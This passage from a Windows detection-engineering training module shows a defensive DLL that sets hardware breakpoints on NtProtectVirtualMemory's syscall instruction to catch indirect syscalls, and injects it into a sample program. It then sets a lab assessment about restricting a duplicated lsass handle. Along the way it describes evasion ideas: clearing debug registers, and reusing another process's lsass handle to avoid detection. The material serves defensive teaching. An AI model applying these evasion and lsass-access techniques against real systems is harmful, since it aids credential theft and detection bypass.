            char msg[512];
            sprintf_s(msg, sizeof(msg),
                "[ALERT] Possible Indirect Syscall:\n"
                "  > Origin                = Unknown Export\n"
                "  > Return Address (RSP) = 0x%p\n"
                "  > Caller Address        = 0x%p\n",
                rsp, caller);

            OutputDebugStringA(msg);

            MessageBoxA(nullptr, "Possible Indirect Syscall Detected!", "Abnormal Behaviour", MB_ICONWARNING);
            TerminateProcess(GetCurrentProcess(), -1);
        }

        pExceptionInfo->ContextRecord->Dr7 = 0;
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    return EXCEPTION_CONTINUE_SEARCH;
}
```

At the DLL entry point, we follow the same approach as in the previous section. The only addition is a call to `GetModuleAddresses` to retrieve the memory boundaries of the three modules of interest. We then set a hardware breakpoint on the address `NtProtectVirtualMemory + 0x12`, which corresponds to the `syscall` instruction within the `NtProtectVirtualMemory` stub in `ntdll.dll`.

```shell
0:020> u ntdll!NtProtectVirtualMemory+0x12 L1
ntdll!NtProtectVirtualMemory+0x12:
00007ffc`a75cda62 0f05            syscall
```

For the rest, we use `NtGetNextThread` to iterate over the threads that already exist in the process (including the main thread) in order to install the hardware breakpoints on them. We also handle newly created threads by installing the breakpoint during `DLL_THREAD_ATTACH`.

```cpp
BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    static PVOID ntProtectAddr = nullptr;
    static PVOID vehHandle = nullptr;

    switch (reason) {
    case DLL_PROCESS_ATTACH: {
        DisableThreadLibraryCalls(hModule);

        // Récupération des plages d'adresses utiles
        if (!GetModuleAddresses("kernel32.dll", &kernel32BaseAddress, &kernel32EndAddress) ||
            !GetModuleAddresses("kernelbase.dll", &kernelbaseBaseAddress, &kernelbaseEndAddress) ||
            !GetModuleAddresses("ntdll.dll", &ntdllBaseAddress, &ntdllEndAddress)) {
            OutputDebugStringA("[-] Failed to retrieve module addresses\n");
            return FALSE;
        }

        ntProtectAddr = (PVOID)((DWORD_PTR)NtProtect + 0x12);

        vehHandle = AddVectoredExceptionHandler(1, exceptionHandler);
        if (!vehHandle) {
            OutputDebugStringA("[-] Failed to add VEH\n");
            return FALSE;
        }

        HANDLE hThread = NULL;
        HANDLE hNewThread = NULL;
        NTSTATUS status = STATUS_SUCCESS;

        do {
            status = NtGetNextThread(GetCurrentProcess(), hThread,
                THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME,
                0, 0, &hNewThread);

            if (NT_SUCCESS(status) && hNewThread != GetCurrentThread()) {
                SetHardwareBreakpoint(hNewThread, ntProtectAddr);

                if (hThread)
                    CloseHandle(hThread);
                hThread = hNewThread;
            }
        } while (NT_SUCCESS(status));

        if (hThread)
            CloseHandle(hThread);

        break;
    }

    case DLL_THREAD_ATTACH: {
        if (ntProtectAddr) {
            HANDLE hThread = GetCurrentThread();
            SuspendThread(hThread);
            SetHardwareBreakpoint(hThread, ntProtectAddr);
            ResumeThread(hThread);
        }
        break;
    }

    case DLL_PROCESS_DETACH: {
        if (vehHandle) {
            RemoveVectoredExceptionHandler(vehHandle);
            vehHandle = nullptr;
        }
        break;
    }

    case DLL_THREAD_DETACH:
        break;
    }

    return TRUE;
}
```

Once the DLL is compiled, we inject it into the `Hell'sHall.exe` process using `InjectDll.exe`.

```shell
C:\>InjectDll.exe /create /path "C:\Low-Level-Detectability\Compiled\Hell'sHall.exe" /dllpath C:\Low-Level-Detectability\Compiled\IndirectSyscallMonitor.dll
[+] Created process with new console (PID: 2932)
[*] Injecting main DLL...
[+] DLL successfully loaded
[+] DLL injected successfully
```

Simply pressing a key starts the execution of `Hell'sHall`, and its indirect syscall invocation on `NtProtectVirtualMemory` is immediately detected by the defensive DLL.

![Command Prompt: DLL injection successful for sHall.exe. Alert box: 'Possible Indirect Syscall Detected!' with OK button.](images/module-311-052.png)

`DebugView++` also reports additional information, such as the value of `RSP` and the address of the caller at the time the indirect system call was invoked:

```text
1	0.000000	11092	Hell'sHall.exe	[ALERT] Possible Indirect Syscall:
2	0.000000	11092	Hell'sHall.exe	  > Origin                = Unknown Export
3	0.000000	11092	Hell'sHall.exe	  > Return Address (RSP) = 0x6a5ed6f878
4	0.000000	11092	Hell'sHall.exe	  > Caller Address        = 0x7ff719ca15b2
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Since nothing is trustworthy in user-mode, a malware with anti-debugging capabilities can check if the <code>DR0</code> register is enabled and filled within the context of its threads and halt its execution or unset the value of <code>DR0</code>.</p>
    </div>
</div>


# Skills Assessment

---

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **EvilHandle.exe**: `C:\Low-Level-Detectability\Skills-Assessment\EvilHandle.exe`

---

When you launch `SystemInformer.exe`, it opens a [handle](https://learn.microsoft.com/en-us/windows/win32/sysinfo/handles-and-objects) to all processes, including `lsass.exe`, with an access mask value of `0x1400`. This value corresponds to a combination of the access rights `PROCESS_QUERY_INFORMATION (0x0400)` and `PROCESS_QUERY_LIMITED_INFORMATION (0x1000)`.

To avoid creating a new handle to `lsass.exe` and evading potential handle-creation detection tools, `EvilHandle.exe` duplicates the handle already opened by `SystemInformer.exe` on `lsass.exe`, effectively inheriting its access.

![System Informer showing 'Find handles or DLLs' search for 'lsass'. Handle properties display granted access as 0x1400 (Query information).](images/module-311-054.png)

Your task is to identify and study the function used by `EvilHandle.exe` to duplicate the handle. Intercept this function and ensure that `EvilHandle.exe` only receives a duplicated handle with access rights limited to `PROCESS_QUERY_LIMITED_INFORMATION (0x1000)`.

Once `EvilHandle.exe` duplicates a handle to `lsass.exe` with access rights exactly equal to `0x1000`, it will display the flag to be submitted below.

![Command Prompt: DLL injection successful for EvilHandle.exe. Output shows handle duplication with granted access 0x1000.](images/module-311-053.png)



<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Don’t forget to launch System Informer so that <code>EvilHandle.exe</code> can effectively duplicate handles from it.</p>
    </div>
</div>


